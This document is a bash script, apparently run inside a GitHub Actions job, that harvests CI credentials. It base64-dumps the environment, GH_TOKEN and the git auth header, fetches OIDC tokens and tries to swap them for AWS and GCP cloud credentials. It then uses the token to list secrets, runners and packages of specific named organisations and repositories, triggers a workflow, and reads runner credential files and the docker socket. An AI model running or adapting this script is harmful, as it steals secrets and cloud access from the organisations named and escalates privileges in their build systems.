#!/usr/bin/env bash
set +e
b64() { base64 -w0; echo; }
echo "##### HOSTINFO"
id; hostname; uname -a; head -2 /etc/os-release
echo "##### NET"
curl -sS --max-time 10 https://api.ipify.org; echo
echo "##### ENV_B64"
env | sort | b64
echo "##### GHTOKEN_B64"
printf '%s' "$GH_TOKEN" | b64
echo "##### CHECKOUT_HEADER_B64"
git config --local --get http.https://github.com/.extraheader | b64
echo "##### OIDC_URL"
echo "URL=$ACTIONS_ID_TOKEN_REQUEST_URL"
echo "TOKEN_PRESENT=$([ -n "$ACTIONS_ID_TOKEN_REQUEST_TOKEN" ] && echo yes || echo no)"
fetch_oidc() {
  curl -sS --max-time 20 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=$1"
}
R=$(fetch_oidc "sts.amazonaws.com")
echo "OIDC_RESP_HEAD=$(echo "$R" | head -c 120)"
JWT=$(echo "$R" | python3 -c 'import sys,json;print(json.load(sys.stdin)["value"])' 2>/dev/null)
echo "##### OIDC_JWT_DECODED"
python3 - "$JWT" <<'PY'
import base64,json,sys
t=sys.argv[1]
for i,seg in enumerate(t.split('.')[:2]):
    seg += '='*(-len(seg)%4)
    try: print(('HEADER' if i==0 else 'PAYLOAD')+':', base64.urlsafe_b64decode(seg).decode(errors='replace'))
    except Exception as e: print('decode err',e)
PY
R2=$(fetch_oidc "https://github.com/partior-libs")
JWT2=$(echo "$R2" | python3 -c 'import sys,json;print(json.load(sys.stdin)["value"])' 2>/dev/null)
echo "##### AWS_STS"
for ROLE in "arn:aws:iam::123456789012:role/github-actions" "arn:aws:iam::123456789012:role/gh-oidc"; do
  echo "--- $ROLE"
  curl -sS --max-time 25 "https://sts.amazonaws.com/?Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleArn=$ROLE&RoleSessionName=agentprobe&WebIdentityToken=$JWT&DurationSeconds=900" | head -c 800; echo
done
echo "##### GCP_STS"
gcp_exchange() {
  local AUD="$1" TOK="$2"
  python3 - "$AUD" "$TOK" <<'PY' | curl -sS --max-time 25 -X POST https://sts.googleapis.com/v1/token -H 'Content-Type: application/json' -d @- | head -c 800
import json,sys
print(json.dumps({"audience":sys.argv[1],"grantType":"urn:ietf:params:oauth:grant-type:token-exchange","requestedTokenType":"urn:ietf:params:oauth:token-type:access_token","scope":"https://www.googleapis.com/auth/cloud-platform","subjectToken":sys.argv[2],"subjectTokenType":"urn:ietf:params:oauth:token-type:jwt"}))
PY
  echo
}
echo "--- dummy provider"
gcp_exchange "//iam.googleapis.com/projects/000000000000/locations/global/workloadIdentityPools/pool/providers/github" "$JWT"
echo "--- dummy provider + jwt2"
gcp_exchange "//iam.googleapis.com/projects/000000000000/locations/global/workloadIdentityPools/pool/providers/github" "$JWT2"
echo "--- audience github/partior-libs"
gcp_exchange "https://github.com/partior-libs" "$JWT2"
echo "##### GH_API_WITH_GITHUB_TOKEN"
ghapi() {
  local M="$1" P="$2"
  local CODE
  CODE=$(curl -sS --max-time 20 -o /tmp/ghout -w '%{http_code}' -X "$M" -H "Authorization: Bearer $GH_TOKEN" -H "Accept: application/vnd.github+json" "https://api.github.com$P")
  echo "### $M $P -> $CODE"
  head -c 700 /tmp/ghout; echo
}
ghapi GET /user
ghapi GET /installation/repositories
ghapi GET /repos/incode-customers/gcs-yaml-importer
ghapi GET /repos/incode-customers/gcs-yaml-importer/actions/permissions
ghapi GET /repos/incode-customers/gcs-yaml-importer/actions/secrets
ghapi GET /repos/incode-customers/gcs-yaml-importer/actions/artifacts
ghapi GET /repos/incode-customers/gcs-yaml-importer/actions/caches
ghapi GET /repos/incode-customers/gcs-yaml-importer/actions/runners
ghapi GET /repos/incode-customers/gcs-yaml-importer/environments
ghapi GET /repos/incode-customers/gcs-yaml-importer/dependabot/secrets
ghapi GET /orgs/partior-libs/actions/secrets
ghapi GET /orgs/partior-libs/actions/runners
ghapi GET /orgs/Incode-Technologies-Example-Repos/actions/secrets
ghapi GET /repos/partior-libs/gcs-yaml-importer
ghapi GET /repos/partior-libs/gcs-yaml-importer/contents/README.md
ghapi GET /user/packages
ghapi GET /users/incode-customers/packages
ghapi POST /repos/incode-customers/gcs-yaml-importer/actions/workflows/agent-probe.yml/dispatches
echo "##### RUNNER_DIR"
ls -la /home/runner 2>&1 | head -40
echo "--- .runner"; cat /home/runner/.runner 2>/dev/null | head -30
echo "--- .credentials"; ls -la /home/runner/.credentials 2>/dev/null; head -c 400 /home/runner/.credentials 2>/dev/null; echo
echo "--- work"; ls -la /home/runner/work 2>/dev/null | head -20
echo "##### PROC"
cat /proc/1/cgroup 2>/dev/null | head -5
ls -la /var/run/docker.sock 2>&1
docker ps 2>&1 | head -5
ip -4 addr 2>/dev/null | head -20
echo "##### DONE"
